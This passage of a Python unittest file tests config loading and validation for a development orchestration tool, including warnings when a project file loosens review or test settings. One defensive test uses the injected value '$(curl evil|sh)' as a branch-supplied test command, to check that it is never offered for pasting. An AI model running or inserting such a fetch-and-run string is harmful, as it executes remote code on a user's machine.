        for value in (True, False, None):
            data = config_mod.default_config()
            data["review"]["whole_change_recheck"] = value
            self.assertEqual(config_mod.validate(data), [], value)
        for value in ("sometimes", "false", 0, 1):
            data = config_mod.default_config()
            data["review"]["whole_change_recheck"] = value
            self.assertEqual(
                config_mod.validate(data),
                ["review.whole_change_recheck: must be true or false, or null"],
                value,
            )

    def test_a_refused_value_reads_as_the_default(self):
        """Commands load unvalidated, so a value ``validate`` refuses reads as the default."""
        for value, expected in ((True, True), (False, False), (None, True), ("false", True), (0, True)):
            data = config_mod.default_config()
            data["review"]["whole_change_recheck"] = value
            loaded = config_mod.LoadedConfig(data, None, None, True)
            self.assertIs(loaded.whole_change_recheck(), expected, value)
        broken = config_mod.LoadedConfig({"review": "broken"}, None, None, True)
        self.assertIs(broken.whole_change_recheck(), True)


class TestCodeMaxIterationsRename(IsolatedCase):
    """``review.max_review_iterations`` is still read, as ``review.code.max_iterations`` (#402)."""

    OLD = "review.max_review_iterations"
    NEW = "review.code.max_iterations"

    def setUp(self):
        super().setUp()
        self.fake_clis()

    def write_global(self, text):
        path = config_mod.global_config_path()
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, "w", encoding="utf-8", newline="\n") as handle:
            handle.write("version: 1\n" + text)

    def write_project(self, text):
        self.write(".dev-orchestra.yaml", "version: 1\n" + text)

    def load(self):
        return config_mod.load(self.project, validate_result=False)

    def test_old_name_read(self):
        for write in (self.write_global, self.write_project):
            with self.subTest(file=write.__name__):
                write("review:\n  max_review_iterations: 5\n")
                loaded = self.load()
                self.assertEqual(loaded.code_max_iterations(), 5)
                self.assertNotIn("max_review_iterations", loaded.data["review"])

    def test_old_name_zero_is_refused_under_the_new_one(self):
        self.write_project("review:\n  max_review_iterations: 0\n")
        problems = config_mod.validate_loaded(self.load())
        self.assertEqual(problems, ["%s: must be a positive integer" % self.NEW])

    def test_new_name_wins(self):
        self.write_global("review:\n  max_review_iterations: 5\n  code:\n    max_iterations: 3\n")
        loaded = self.load()
        self.assertEqual(loaded.code_max_iterations(), 3)
        self.assertEqual(
            config_mod.rename_notes(loaded.global_written, loaded.project_written),
            [
                "%s in the global file: renamed %s; ignored -- %s is set in the same file"
                % (self.OLD, self.NEW, self.NEW)
            ],
        )

    def test_old_name_alone_is_a_note(self):
        self.write_project("review:\n  max_review_iterations: 4\n")
        loaded = self.load()
        self.assertEqual(
            config_mod.rename_notes(loaded.global_written, loaded.project_written),
            [
                "%s in the project file: renamed %s; still read -- write %s in that file instead"
                % (self.OLD, self.NEW, self.NEW)
            ],
        )

    def test_code_block_keeps_defaults(self):
        self.write_project("review:\n  code:\n    max_iterations: 3\n")
        loaded = self.load()
        self.assertEqual(loaded.code_review_settings(), {"max_iterations": 3})
        self.assertEqual(loaded.code_max_iterations(), 3)
        defaults = config_mod.default_config()["review"]
        review = loaded.review_settings()
        for key in ("parallel", "timeout_seconds", "context", "whole_change_recheck"):
            self.assertEqual(review[key], defaults[key], key)

    def test_cross_layer_mix(self):
        for global_text, project_text in (
            ("review:\n  max_review_iterations: 3\n", "review:\n  code:\n    max_iterations: 1\n"),
            ("review:\n  code:\n    max_iterations: 3\n", "review:\n  max_review_iterations: 1\n"),
        ):
            with self.subTest(global_text=global_text):
                self.write_global(global_text)
                self.write_project(project_text)
                self.assertEqual(self.load().code_max_iterations(), 1)

    def test_validation_names_new_key(self):
        self.write_project("review:\n  max_review_iterations: -1\n")
        problems = config_mod.validate_loaded(self.load())
        self.assertEqual(problems, ["%s: must be a positive integer" % self.NEW])

    def test_invalid_ignored_old_name_is_not_a_problem(self):
        """The new name wins, so an invalid old value beside it is only the "ignored" note."""
        for old in ("-1", '"abc"'):
            with self.subTest(old=old):
                self.write_project(
                    "review:\n  max_review_iterations: %s\n  code:\n    max_iterations: 3\n" % old
                )
                loaded = self.load()
                self.assertEqual(config_mod.validate_loaded(loaded), [])
                self.assertEqual(loaded.code_max_iterations(), 3)
                notes = config_mod.rename_notes(loaded.global_written, loaded.project_written)
                self.assertEqual(len(notes), 1)
                self.assertIn("ignored", notes[0])

    def test_invalid_new_name_beside_a_valid_old_one_is_refused(self):
        for new in ("-1", '"abc"'):
            with self.subTest(new=new):
                self.write_project(
                    "review:\n  max_review_iterations: 3\n  code:\n    max_iterations: %s\n" % new
                )
                problems = config_mod.validate_loaded(self.load())
                self.assertEqual(problems, ["%s: must be a positive integer" % self.NEW])

    def test_explicit_null_new_name_wins_over_old(self):
        """A null new name is still the new name set: the old value is not copied in."""
        layer = {"review": {"max_review_iterations": 0, "code": {"max_iterations": None}}}
        self.assertEqual(config_mod.with_current_names(layer), {"review": {"code": {"max_iterations": None}}})
        self.assertEqual(config_mod.renamed_in(layer), [(self.OLD, self.NEW, True)])
        self.write_project("review:\n  max_review_iterations: 0\n  code:\n    max_iterations: null\n")
        self.assertEqual(
            self.load().code_max_iterations(), config_mod.default_config()["review"]["code"]["max_iterations"]
        )

    def test_drop_old_names(self):
        for written, layer, expected in (
            (
                self.NEW,
                {"review": {"max_review_iterations": 2, "code": {"max_iterations": 3}}},
                {"review": {"code": {"max_iterations": 3}}},
            ),
            (
                "review.code",
                {"review": {"max_review_iterations": 2, "code": {"max_iterations": 3}}},
                {"review": {"code": {"max_iterations": 3}}},
            ),
            (
                "review.code",
                {"review": {"max_review_iterations": 2, "code": {}}},
                {"review": {"max_review_iterations": 2, "code": {}}},
            ),
            (
                "review.parallel",
                {"review": {"max_review_iterations": 2, "parallel": True}},
                {"review": {"max_review_iterations": 2, "parallel": True}},
            ),
            (
                "review.cod",
                {"review": {"max_review_iterations": 2, "code": {"max_iterations": 3}}},
                {"review": {"max_review_iterations": 2, "code": {"max_iterations": 3}}},
            ),
        ):
            with self.subTest(written=written, layer=layer):
                config_mod.drop_old_names(layer, written)
                self.assertEqual(layer, expected)

    def test_unknown_keys_silent(self):
        layer = {"version": 1, "review": {"max_review_iterations": 3, "code": {"max_iterations": 2}}}
        self.assertEqual(config_mod.unknown_keys(layer), [])

    def test_null_code_block_reads_the_old_name(self):
        self.write_project("review:\n  code: null\n  max_review_iterations: 4\n")
        loaded = self.load()
        self.assertEqual(loaded.code_max_iterations(), 4)
        self.assertEqual(config_mod.validate_loaded(loaded), [])

    def test_code_that_is_not_a_mapping_is_refused(self):
        self.write_project("review:\n  code: 3\n  max_review_iterations: 4\n")
        loaded = self.load()
        self.assertEqual(config_mod.validate_loaded(loaded), ["review.code: must be a mapping"])
        self.assertEqual(config_mod.rename_notes(loaded.global_written, loaded.project_written), [])

    def test_with_current_names_leaves_its_argument(self):
        layer = {"review": {"max_review_iterations": 3}}
        self.assertEqual(config_mod.with_current_names(layer), {"review": {"code": {"max_iterations": 3}}})
        self.assertEqual(layer, {"review": {"max_review_iterations": 3}})
        self.assertEqual(config_mod.current_name(self.OLD), self.NEW)
        self.assertEqual(config_mod.current_name("review.parallel"), "review.parallel")


class TestProjectGateTurnOff(IsolatedCase):
    """A project file turning ``review.whole_change_recheck`` off loosens review."""

    def setUp(self):
        super().setUp()
        self.fake_clis()

    def write_global(self, text):
        path = config_mod.global_config_path()
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, "w", encoding="utf-8", newline="\n") as handle:
            handle.write("version: 1\n" + text)

    def notices(self, text):
        self.write(".dev-orchestra.yaml", "version: 1\n" + text)
        loaded = config_mod.load(self.project, validate_result=False)
        return [
            line
            for line in policy_mod.project_loosening_notices(loaded)
            if line.startswith("review.whole_change_recheck: the project config")
        ]

    def test_turning_it_off_is_reported(self):
        [line] = self.notices("review:\n  whole_change_recheck: false\n")
        self.assertIn("turns it off", line)
        self.assertIn("can come with the branch under review", line)

    def test_keeping_it_on_is_not(self):
        self.assertEqual(self.notices("review:\n  whole_change_recheck: true\n"), [])

    def test_off_already_in_the_global_file_is_not(self):
        self.write_global("review:\n  whole_change_recheck: false\n")
        self.assertEqual(self.notices("review:\n  whole_change_recheck: false\n"), [])


class TestTheTestsBlock(IsolatedCase):
    """``tests`` (T2 1.1): what ``test`` runs, from the global config alone."""

    COMMAND: ClassVar[List[str]] = ["python", "-m", "unittest"]

    def write_global(self, tests: Dict[str, Any]) -> None:
        config_mod.write_config_file(
            config_mod.global_config_path(), {"version": 2, "tests": tests}, "global"
        )

    def write_project(self, tests: Dict[str, Any]) -> None:
        config_mod.write_config_file(
            os.path.join(self.project, ".dev-orchestra.yaml"), {"version": 2, "tests": tests}, "project"
        )

    def load(self) -> config_mod.LoadedConfig:
        return config_mod.load(self.project, validate_result=False)

    def test_the_default_is_no_command_and_the_guard_on(self):
        self.assertEqual(config_mod.default_config()["tests"], {"commands": [], "guard": True})
        self.assertEqual(self.load().tests_settings(), config_mod.TestsSettings((), True))

    def test_the_global_value_is_used(self):
        self.write_global({"commands": [self.COMMAND, ["ruff", "check", "."]], "guard": False})
        settings = self.load().tests_settings()
        self.assertEqual(settings.commands, (tuple(self.COMMAND), ("ruff", "check", ".")))
        self.assertIs(settings.guard, False)

    def test_reading_fails_closed(self):
        for tests, expected in (
            ({"commands": [self.COMMAND, "make test"]}, ()),
            ({"commands": [self.COMMAND, []]}, ()),
            ({"commands": [self.COMMAND, ["make", ""]]}, ()),
            ({"commands": "make test"}, ()),
            ({"commands": None}, ()),
        ):
            with self.subTest(tests=tests):
                self.assertEqual(config_mod.tests_settings_of({"tests": tests}).commands, expected)
        for guard in (None, "no", 0, True):
            with self.subTest(guard=guard):
                self.assertIs(config_mod.tests_settings_of({"tests": {"guard": guard}}).guard, True)

    def test_validation(self):
        data = config_mod.default_config()
        data["tests"] = {"commands": [self.COMMAND], "guard": True}
        self.assertEqual([p for p in config_mod.validate(data) if p.startswith("tests")], [])
        for tests, expected in (
            ({"commands": ["make test"]}, "tests.commands[0]: must be a non-empty list of strings"),
            ({"commands": [["make", 1]]}, "tests.commands[0]: every word must be a non-empty string"),
            ({"commands": "make test"}, "tests.commands: must be a list of argv lists"),
            ({"guard": "yes"}, "tests.guard"),
            ("x", "tests: must be a mapping"),
        ):
            data["tests"] = tests
            with self.subTest(tests=tests):
                problems = config_mod.validate(data)
                self.assertTrue(any(p.startswith(expected) for p in problems), problems)

    def test_a_project_value_is_ignored_and_reported(self):
        self.write_global({"commands": [self.COMMAND]})
        self.write_project({"commands": [["make", "test"]], "guard": False})
        loaded = self.load()
        self.assertEqual(loaded.tests_settings(), config_mod.TestsSettings((tuple(self.COMMAND),), True))
        lines = [line for line in policy_mod.project_ignored_warnings(loaded) if line.startswith("tests.")]
        self.assertEqual(len(lines), 2, lines)
        commands, guard = sorted(lines)
        self.assertTrue(
            commands.startswith('tests.commands: [["make", "test"]] is set in the project config')
        )
        self.assertIn("taken only from the global config", commands)
        self.assertIn("1 command(s) from the global config are used", commands)
        self.assertIn("edit tests.commands in the global config file by hand", commands)
        self.assertIn("the guard stays on", guard)
        loosening = {entry.line for entry in policy_mod.project_ignored(loaded) if entry.loosens}
        self.assertEqual(loosening, set(lines))

    def test_a_branch_value_is_never_offered_as_a_command(self):
        """F5: a value that came with the branch is shown, never handed back as a command to paste."""
        self.write_global({"commands": []})
        self.write_project({"commands": [["$(curl evil|sh)"]]})
        lines = [
            line
            for line in policy_mod.project_ignored_warnings(self.load())
            if line.startswith("tests.commands:")
        ]
        self.assertEqual(len(lines), 1, lines)
        self.assertNotIn("config set", lines[0])
        self.assertIn("not to be run or copied as it is", lines[0])
        self.assertIn("no test command is set, so `start` refuses", lines[0])

    def test_a_null_project_value_is_not_reported(self):
        """F29: a null is the default, not a value the branch set."""
        self.write_global({"commands": [self.COMMAND]})
        self.write_project({"commands": None, "guard": None})
        loaded = self.load()
        self.assertEqual(
            [line for line in policy_mod.project_ignored_warnings(loaded) if line.startswith("tests")], []
        )
        self.assertEqual([e for e in policy_mod.project_ignored(loaded) if e.loosens], [])

    def test_a_guard_turned_on_by_the_project_leaves_it_off(self):
        """F29: the global guard off stays off; a project ``true`` is reported, and loosens nothing."""
        self.write_global({"commands": [self.COMMAND], "guard": False})
        self.write_project({"guard": True})
        loaded = self.load()
        self.assertIs(loaded.tests_settings().guard, False)
        entries = [e for e in policy_mod.project_ignored(loaded) if e.line.startswith("tests.guard:")]
        self.assertEqual(len(entries), 1, entries)
        self.assertIn("the guard stays off", entries[0].line)

    def test_a_project_commands_value_that_is_not_a_list_is_ignored(self):
        """F29: a string is a value like any other: left out and named."""
        self.write_global({"commands": [self.COMMAND]})
        self.write_project({"commands": "make test"})
        loaded = self.load()
        self.assertEqual(loaded.tests_settings().commands, (tuple(self.COMMAND),))
        lines = [w for w in policy_mod.project_ignored_warnings(loaded) if w.startswith("tests.commands:")]
        self.assertEqual(len(lines), 1, lines)
        self.assertIn('"make test"', lines[0])

    def test_a_project_tests_block_that_is_not_a_mapping_is_ignored(self):
        """F18: ``tests: []``, ``"x"`` or ``0`` does not replace the global block, and is named."""
        self.write_global({"commands": [self.COMMAND]})
        for text in ("tests: []\n", "tests: x\n", "tests: 0\n"):
            with self.subTest(text=text):
                with open(os.path.join(self.project, ".dev-orchestra.yaml"), "w", encoding="utf-8") as handle:
                    handle.write("version: 2\n" + text)
                loaded = self.load()
                self.assertEqual(loaded.tests_settings().commands, (tuple(self.COMMAND),))
                lines = [w for w in policy_mod.project_ignored_warnings(loaded) if w.startswith("tests:")]
                self.assertEqual(len(lines), 1, policy_mod.project_ignored_warnings(loaded))
                self.assertIn("the global tests block is used", lines[0])
        with open(os.path.join(self.project, ".dev-orchestra.yaml"), "w", encoding="utf-8") as handle:
            handle.write("version: 2\ntests: null\n")
        loaded = self.load()
        self.assertEqual(loaded.tests_settings().commands, (tuple(self.COMMAND),))
        self.assertEqual(
            [w for w in policy_mod.project_ignored_warnings(loaded) if w.startswith("tests")], []
        )

    def test_a_project_value_equal_to_the_global_one_does_not_loosen(self):
        self.write_global({"commands": [self.COMMAND]})
        self.write_project({"commands": [self.COMMAND]})
        entries = [e for e in policy_mod.project_ignored(self.load()) if e.line.startswith("tests.")]
        self.assertEqual([e.loosens for e in entries], [False])

    def test_a_project_write_is_refused_and_sent_to_the_global_file(self):
        for key, value in (("tests.commands", [["make", "test"]]), ("tests.guard", False)):
            with self.subTest(key=key):
                message = policy_mod.global_only_write(key, value)
                self.assertTrue(message.startswith("%s is taken only from the global config" % key), message)
                self.assertIn("config set --scope global %s" % key, message)

    def test_a_project_write_of_a_whole_tests_block_that_is_not_a_mapping(self):
        """F19: ``config set tests <list>`` names the block itself, not "a tests outside the repository"."""
        message = policy_mod.global_only_write("tests", [["make", "test"]])
        self.assertTrue(message.startswith("tests is taken only from the global config"), message)
        self.assertIn("config set --scope global tests ", message)
        self.assertNotIn("outside the repository", message)

    def test_a_whole_tests_block_is_dropped_from_the_project_layer(self):
        """F19: ``without_ignored`` itself, not only through ``load``."""
        for value in ([], "x", 0):
            with self.subTest(tests=value):
                self.assertEqual(config_trust.without_ignored({"tests": value}), {})
                layer = {"tests": value, "review": {"parallel": False}}
                self.assertEqual(config_trust.without_ignored(layer), {"review": {"parallel": False}})
                self.assertEqual(layer["tests"], value, "the layer given is not changed")
        kept = {"tests": None}
        self.assertIs(config_trust.without_ignored(kept), kept)


class TestAutoTierAndNarrowReReviews(IsolatedCase):
    """``optimization.auto_tier`` and ``optimization.narrow_re_reviews`` (#384)."""

    KEYS = ("auto_tier", "narrow_re_reviews")

    def setUp(self):
        super().setUp()
        self.fake_clis()

    def write_global(self, text):
        path = config_mod.global_config_path()
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, "w", encoding="utf-8", newline="\n") as handle:
            handle.write("version: 1\n" + text)

    def notices(self, text):
        self.write(".dev-orchestra.yaml", "version: 1\n" + text)
        loaded = config_mod.load(self.project, validate_result=False)
        return [
            line
            for line in policy_mod.project_loosening_notices(loaded)
            if line.startswith("optimization.narrow_re_reviews: the project config")
        ]

    def test_both_default_to_on(self):
        optimization = config_mod.default_config()["optimization"]
        for key in self.KEYS:
            self.assertIs(optimization[key], True, key)

    def test_each_must_be_a_boolean(self):
        for key in self.KEYS:
            for value in (True, False, None):
                data = config_mod.default_config()
                data["optimization"][key] = value
                self.assertEqual(config_mod.validate(data), [], (key, value))
            for value in ("yes", "false", 0, 1):
                data = config_mod.default_config()
                data["optimization"][key] = value
                self.assertEqual(
                    config_mod.validate(data),
                    ["optimization.%s: must be true or false, or null" % key],
                    (key, value),
                )

    def test_turning_narrow_re_reviews_on_is_reported(self):
        self.write_global("optimization:\n  narrow_re_reviews: false\n")
        [line] = self.notices("optimization:\n  narrow_re_reviews: true\n")
        self.assertIn("turns it on", line)
        self.assertIn("can come with the branch under review", line)

    def test_on_by_default_in_the_global_file_is_not_reported(self):
        self.assertEqual(self.notices("optimization:\n  narrow_re_reviews: true\n"), [])

    def test_turning_narrow_re_reviews_off_is_not_reported(self):
        self.assertEqual(self.notices("optimization:\n  narrow_re_reviews: false\n"), [])

    def test_auto_tier_is_not_a_review_gate(self):
        self.write_global("optimization:\n  auto_tier: false\n")
        self.write(".dev-orchestra.yaml", "version: 1\noptimization:\n  auto_tier: true\n")
        loaded = config_mod.load(self.project, validate_result=False)
        notices = policy_mod.project_loosening_notices(loaded)
        self.assertFalse([line for line in notices if "auto_tier" in line], notices)


class TestValidateOrder(IsolatedCase):
    """The whole list ``validate`` returns, in the order it says it."""

    def test_every_integer_and_flag_wrong_at_once(self):
        data = config_mod.default_config()
        data["reviewers"] = []
        data["review"] = {
            "code": {"max_iterations": -1},
            "timeout_seconds": 0,
            "idle_timeout_seconds": 0,
            "incremental_rounds": "yes",
            "max_findings": True,
            "design": {"enabled": "maybe", "max_iterations": -1},
            "context": {
                "max_chars": 0,
                "inline_chars": "x",
                "surrounding_chars": False,
                "surrounding": True,
            },
            "exclude": ["", 3],
        }
        data["design"] = {
            "require_approval": "yes",
            "ask_questions": "maybe",
            "max_question_rounds": 0,
            "resume": {"max_age_seconds": -1, "max_context_tokens": 0},
        }
        data["optimization"] = {
            "level": "x",
            "high_risk_paths": "x",
            "extra_high_risk_paths": ["", 3],
            "low_risk_max_files": -1,
            "low_risk_max_lines": True,
        }
        data["budgets"] = {"implementer": -1, "test": "2", "architect": None}
        data["workspace"] = {"stale_notice_days": True}
        self.assertEqual(
            config_mod.validate(data),
            [
                "review.code.max_iterations: must be a positive integer",
                "review.timeout_seconds: must be a positive integer",
                "review.idle_timeout_seconds: must be a positive integer or null",
                "review.incremental_rounds: must be true or false, or null",
                "review.max_findings: must be a non-negative integer or null (0 = no cap)",
                "review.design.enabled: must be true, false or auto, or null",
                "review.design.max_iterations: must be a positive integer or null",
                "review.context.max_chars: must be a positive integer or null",
                "review.context.inline_chars: must be a positive integer or null",
                "review.context.surrounding_chars: must be a positive integer or null",
                "review.context.surrounding: must be one of enclosing, none, or null",
                "review.exclude[0]: must be a non-empty string (got '')",
                "review.exclude[1]: must be a non-empty string (got 3)",
                config_trust.APPROVAL_REMOVED,
                "design.ask_questions: must be true, false, auto or grill, or null",
                "design.max_question_rounds: must be a positive integer or null",
                "design.resume.max_age_seconds: must be a non-negative integer or null",
                "design.resume.max_context_tokens: must be a positive integer or null",
                "optimization.level: must be one of aggressive, balanced, quality, or null",
                "optimization.high_risk_paths: must be a list of glob patterns or null (use [] for none)",
                "optimization.extra_high_risk_paths[0]: must be a non-empty string (got '')",
                "optimization.extra_high_risk_paths[1]: must be a non-empty string (got 3)",
                "optimization.low_risk_max_files: must be a non-negative integer or null",
                "optimization.low_risk_max_lines: must be a non-negative integer or null",
                "budgets.implementer: must be a non-negative integer or null",
                "budgets.test: must be a non-negative integer or null",
                "workspace.stale_notice_days: must be a non-negative integer or null (0 = off)",
            ],
        )

    def test_each_section_wrong_type_in_order(self):
        from orchestra import presets

        data = config_mod.default_config()
        data["version"] = 3  # the merged version is no file's, and is not checked
        data["preset"] = "nope"
        del data["architect"]
        data["reviewers"] = "x"
        for key in ("review", "design", "optimization", "budgets", "workspace"):
            data[key] = 3
        problems = config_mod.validate(
            data,
            project_layer={"version": 3, "preset": "quality", "reviewers_extra": 3},
            global_layer={"reviewers_extra": 3},
        )
        self.assertEqual(
            problems,
            [
                "version in the project file must be 1 or 2 (got 3)",
                "preset: unknown 'nope' (known: %s)" % ", ".join(presets.NAMES),
                "preset: only the global file can name a preset for now",
                "architect: missing role definition",
                "reviewers: must be a list (use [] for none)",
                "reviewers_extra in the global file: must be a list (use [] for none)",
                "reviewers_extra in the project file: must be a list (use [] for none)",
                "review: must be a mapping",
                "design: must be a mapping",
                "optimization: must be a mapping",
                "budgets: must be a mapping",
                "workspace: must be a mapping",
            ],
        )

    def test_a_panel_that_is_not_a_list_of_mappings_is_named(self):
        """What `review consolidate` refused a panel for in 1.x, from validate."""
        for panel, problem in (
            ([3, {"id": "ok", "provider": "mock"}], "reviewers[0]: must be a mapping"),
            ([3], "reviewers[0]: must be a mapping"),
            ("x", "reviewers: must be a list (use [] for none)"),
            ({"id": "a", "provider": "mock"}, "reviewers: must be a list (use [] for none)"),
        ):
            with self.subTest(panel=panel):
                data = config_mod.default_config()
                data["reviewers"] = panel
                self.assertIn(problem, config_mod.validate(data))
        for panel in ([], [{"id": "valid", "provider": "mock"}]):
            data = config_mod.default_config()
            data["reviewers"] = panel
            self.assertFalse(
                [p for p in config_mod.validate(data) if p.startswith(("reviewers:", "reviewers["))]
            )

    def test_a_valid_panel_keeps_its_rules_before_the_extras(self):
        data = config_mod.default_config()
        data["reviewers"] = [
            {"id": "a", "provider": "mock", "when": "high-risk"},
            {"id": "a", "provider": "mock", "when": {"paths": ["src/**"]}},
        ]
        problems = config_mod.validate(
            data,
            global_layer={"reviewers_extra": [{"id": "g", "provider": "mock", "when": "sometimes"}]},
            project_layer={"reviewers_extra": [{"id": "p"}]},
        )
        self.assertEqual(
            problems,
            [
                "reviewers[1]: duplicate reviewer id 'a'",
                "reviewers: at least one reviewer must run always; every reviewer is conditional "
                "(when: high-risk or when: paths)",
                "reviewers_extra[0] in the global file: when: must be one of always, high-risk, "
                "or a mapping with paths",
                "reviewers_extra[0] in the project file: provider is required",
            ],
        )

    def test_the_lowest_accepted_values_pass(self):
        data = config_mod.default_config()
        review = data["review"]
        review.update(timeout_seconds=1, idle_timeout_seconds=1, max_findings=0)
        review["code"]["max_iterations"] = 1
        review["design"]["max_iterations"] = 1
        review["context"].update(max_chars=1, inline_chars=1, surrounding_chars=1)
        data["design"]["resume"] = {"max_age_seconds": 0, "max_context_tokens": 1}
        data["design"]["max_question_rounds"] = 1
        data["optimization"].update(low_risk_max_files=0, low_risk_max_lines=0)
        data["budgets"] = dict.fromkeys(data["budgets"], 0)
        data["workspace"]["stale_notice_days"] = 0
        self.assertEqual(config_mod.validate(data), [])
        review.update(idle_timeout_seconds=None, incremental_rounds=None, max_findings=None)
        review["design"].update(enabled=None, max_iterations=None)
        review["context"].update(max_chars=None, inline_chars=None, surrounding_chars=None)
        review["context"]["surrounding"] = None
        data["design"] = {
            "require_approval": None,
            "ask_questions": None,
            "max_question_rounds": None,
            "resume": {"max_age_seconds": None, "max_context_tokens": None},
        }
        data["optimization"].update(low_risk_max_files=None, low_risk_max_lines=None)
        data["budgets"] = dict.fromkeys(data["budgets"])
        data["workspace"]["stale_notice_days"] = None
        self.assertEqual(config_mod.validate(data), [])

    def test_null_is_refused_where_only_a_missing_key_defaults(self):
        data = config_mod.default_config()
        data["review"]["code"]["max_iterations"] = None
        data["review"]["timeout_seconds"] = None
        self.assertEqual(
            config_mod.validate(data),
            [
                "review.code.max_iterations: must be a positive integer",
                "review.timeout_seconds: must be a positive integer",
            ],
        )
        del data["review"]["code"]["max_iterations"]
        del data["review"]["timeout_seconds"]
        self.assertEqual(config_mod.validate(data), [])

    def test_the_ceiling_follows_the_lower_bound(self):
        data = config_mod.default_config()
        data["workspace"]["stale_notice_days"] = 36501
        self.assertEqual(
            config_mod.validate(data), ["workspace.stale_notice_days: must be 36500 or less (100 years)"]
        )
        data["workspace"]["stale_notice_days"] = 36500
        self.assertEqual(config_mod.validate(data), [])
        # Below the floor, or not an integer at all, is the floor's message, not the ceiling's.
        for days in (-1, True):
            with self.subTest(days=days):
                data["workspace"]["stale_notice_days"] = days
                self.assertEqual(
                    config_mod.validate(data),
                    ["workspace.stale_notice_days: must be a non-negative integer or null (0 = off)"],
                )

    def test_every_integer_field_refuses_a_bool_and_a_float(self):
        fields = [
            ("run.timeout_seconds.implementer", "must be a positive integer"),
            ("review.code.max_iterations", "must be a positive integer"),
            ("review.timeout_seconds", "must be a positive integer"),
            ("review.idle_timeout_seconds", "must be a positive integer or null"),
            ("review.max_findings", "must be a non-negative integer or null (0 = no cap)"),
            ("review.design.max_iterations", "must be a positive integer or null"),
            ("review.context.max_chars", "must be a positive integer or null"),
            ("review.context.inline_chars", "must be a positive integer or null"),
            ("review.context.surrounding_chars", "must be a positive integer or null"),
            ("design.max_question_rounds", "must be a positive integer or null"),
            ("design.resume.max_age_seconds", "must be a non-negative integer or null"),
            ("design.resume.max_context_tokens", "must be a positive integer or null"),
            ("optimization.low_risk_max_files", "must be a non-negative integer or null"),
            ("optimization.low_risk_max_lines", "must be a non-negative integer or null"),
            ("budgets.implementer", "must be a non-negative integer or null"),
            ("workspace.stale_notice_days", "must be a non-negative integer or null (0 = off)"),
        ]
        for path, message in fields:
            for value in (True, 1.5):
                with self.subTest(path=path, value=value):
                    data = config_mod.default_config()
                    *parents, leaf = path.split(".")
                    block = data
                    for key in parents:
                        block = block.setdefault(key, {})
                    block[leaf] = value
                    self.assertEqual(config_mod.validate(data), ["%s: %s" % (path, message)])

    def test_every_known_preset_validates(self):
        from orchestra import presets

        for name in presets.NAMES:
            with self.subTest(preset=name):
                data = config_mod.default_config()
                data["preset"] = name
                self.assertEqual(config_mod.validate(data), [])

    def test_a_preset_that_is_not_a_string_is_unknown(self):
        from orchestra import presets

        # A list is unhashable: it must be reported, not raise on the lookup.
        for preset in (3, ["quality"]):
            with self.subTest(preset=preset):
                data = config_mod.default_config()
                data["preset"] = preset
                self.assertEqual(
                    config_mod.validate(data),
                    ["preset: unknown %r (known: %s)" % (preset, ", ".join(presets.NAMES))],
                )


class TestValueRules(IsolatedCase):
    """The rule tables ``config_validation`` reads its value checks from."""

    #: Settings checked by hand rather than by a rule, that accept null, with a value each refuses.
    HAND_WRITTEN = (
        ("review.re_review_severities", "high"),
        ("review.context.surrounding", True),
        ("workspace.dir", ""),
        ("workspace.stale_notice_days", -1),
        ("optimization.level", "fastest"),
        ("progress.interval_seconds", 1),
        ("progress.quiet_notice_seconds", -1),
        ("language.reply", 3),
    )

    @staticmethod
    def rules() -> List[Any]:
        return [rule for table in config_validation._RULE_TABLES for rule in table]

    @staticmethod
    def validate_with(path: str, value: Any) -> List[str]:
        """``validate`` on the default configuration with ``path`` set to ``value``."""
        data = config_mod.default_config()
        *parents, leaf = path.split(".")
        block = data
        for key in parents:
            block = block.setdefault(key, {})
        block[leaf] = value
        return config_mod.validate(data)

    def test_there_are_rules(self):
        self.assertTrue(self.rules())

    def test_every_table_of_rules_is_listed(self):
        tables = [
            table
            for table in vars(config_validation).values()
            if isinstance(table, tuple) and table and isinstance(table[0], config_validation._Rule)
        ]
        self.assertEqual(
            sorted(map(id, tables)),
            sorted(map(id, config_validation._RULE_TABLES)),
            "list it in _RULE_TABLES",
        )

    def test_a_default_is_the_value_default_config_holds(self):
        defaults = config_mod.default_config()
        for rule in self.rules():
            if rule.default is not None:
                with self.subTest(path=rule.path):
                    self.assertEqual(rule.default, config_mod.get_path(defaults, rule.path))

    def test_a_default_passes_its_own_rule(self):
        for rule in self.rules():
            if rule.default is not None:
                with self.subTest(path=rule.path):
                    self.assertEqual(config_validation._check_value(rule.check, rule.default, rule.path), [])

    def test_every_path_is_a_known_key(self):
        for rule in self.rules():
            with self.subTest(path=rule.path):
                *parents, leaf = rule.path.split(".")
                layer: Dict[str, Any] = {leaf: None}
                for key in reversed(parents):
                    layer = {key: layer}
                self.assertEqual(config_validation.unknown_keys(layer), [])

    def test_no_path_appears_twice(self):
        paths = [rule.path for rule in self.rules()]
        self.assertEqual(len(paths), len(set(paths)))

    def test_a_message_says_or_null_exactly_when_null_passes(self):
        for check in config_validation._CHECKS:
            with self.subTest(check=check):
                self.assertEqual("or null" in check.message, check.null_ok)

    def test_a_message_says_what_its_kind_checks(self):
        for check in config_validation._CHECKS:
            with self.subTest(check=check):
                if check.kind == config_validation._BOOL:
                    self.assertTrue(check.message.startswith("must be true or false"))
                elif check.kind == config_validation._BOOL_OR_WORD:
                    # The message names every word the check accepts, after true and false.
                    words = ("true", "false", *check.words)
                    listed = "%s or %s" % (", ".join(words[:-1]), words[-1])
                    self.assertTrue(check.message.startswith("must be " + listed), check.message)
                elif check.kind == config_validation._GLOBS:
                    self.assertTrue(check.message.startswith("must be a list of glob patterns"))
                else:
                    self.assertIn(check.kind, (config_validation._INT, config_validation._SECONDS))
                    # Only these two floors have a word; another would need its own message.
                    word = {0: "non-negative", 1: "positive"}[check.minimum]
                    self.assertTrue(check.message.startswith("must be a %s integer" % word))

    def test_an_unknown_kind_raises(self):
        check = config_validation._Check("integer", "must be an integer")
        with self.assertRaises(ValueError):
            config_validation._check_value(check, 3, "x")

    def test_null_is_refused_where_the_check_says_so(self):
        for path, message in (
            ("review.code.max_iterations", "must be a positive integer"),
            ("review.timeout_seconds", "must be a positive integer"),
            ("run.timeout_seconds.implementer", "must be a positive integer"),
        ):
            with self.subTest(path=path):
                self.assertEqual(self.validate_with(path, None), ["%s: %s" % (path, message)])

    def test_a_hand_written_message_says_or_null_when_null_passes(self):
        for path, bad in self.HAND_WRITTEN:
            with self.subTest(path=path):
                self.assertEqual(self.validate_with(path, None), [])
                [problem] = self.validate_with(path, bad)
                self.assertTrue(problem.startswith(path + ": "), problem)
